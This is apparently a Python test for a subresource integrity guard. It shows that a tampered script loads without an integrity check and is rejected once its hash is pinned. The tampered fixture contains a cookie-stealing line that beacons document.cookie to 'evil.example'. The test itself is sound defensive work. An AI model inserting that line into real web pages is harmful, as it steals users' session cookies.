#!/usr/bin/env python3
"""Two-way proof for imprint: a tampered script loads when there is no integrity
check and is rejected when pinned with SRI; the genuine script verifies."""
import importlib.util
import os
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("imprint", os.path.join(HERE, "..", "..", "src", "appsec_gates", "guards", "imprint.py"))
im = importlib.util.module_from_spec(spec)
spec.loader.exec_module(im)

GENUINE = b"(function(){window.app=window.app||{};window.app.ready=true;})();"
TAMPERED = GENUINE + b"\nnavigator.sendBeacon('https://evil.example', document.cookie);"

passed = failed = 0


def check(name, cond, detail=""):
    global passed, failed
    if cond:
        print(f"  PASS: {name}"); passed += 1
    else:
        print(f"  FAIL: {name} {detail}"); failed += 1


def main():
    pinned = im.compute_sri(GENUINE, "sha384")

    # SRI token is well-formed.
    check("compute_sri produces a sha384- token", pinned.startswith("sha384-") and len(pinned) > 10)

    # 1) The attack is real: with no integrity check, tampered bytes load.
    check("the attack is real: tampered script loads when there is no SRI",
          im.verify_unsafe(TAMPERED) is True)

    # 2) SRI rejects the tampered script.
    check("SRI rejects the tampered script against the pinned hash",
          im.verify_safe(TAMPERED, pinned) is False)

    # 3) SRI accepts the genuine script.
    check("SRI accepts the genuine script", im.verify_safe(GENUINE, pinned) is True)

    # 4) A one-byte change breaks the match (hash sensitivity).
    check("SRI rejects a one-byte modification", im.verify_safe(GENUINE + b" ", pinned) is False)

    # 5) sha256 and sha512 tokens round-trip as well.
    for algo in ("sha256", "sha512"):
        tok = im.compute_sri(GENUINE, algo)
        check(f"SRI verifies with a {algo} token", im.verify_safe(GENUINE, tok) is True)

    # 6) A malformed / unknown-algo token is rejected, not crashed on.
    check("SRI rejects a malformed token", im.verify_safe(GENUINE, "not-a-token") is False)
    check("SRI rejects an unknown algorithm", im.verify_safe(GENUINE, "md5-abc") is False)

    print()
    print("=" * 46)
    print(f" imprint subresource integrity: {passed} passed, {failed} failed")
    print("=" * 46)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
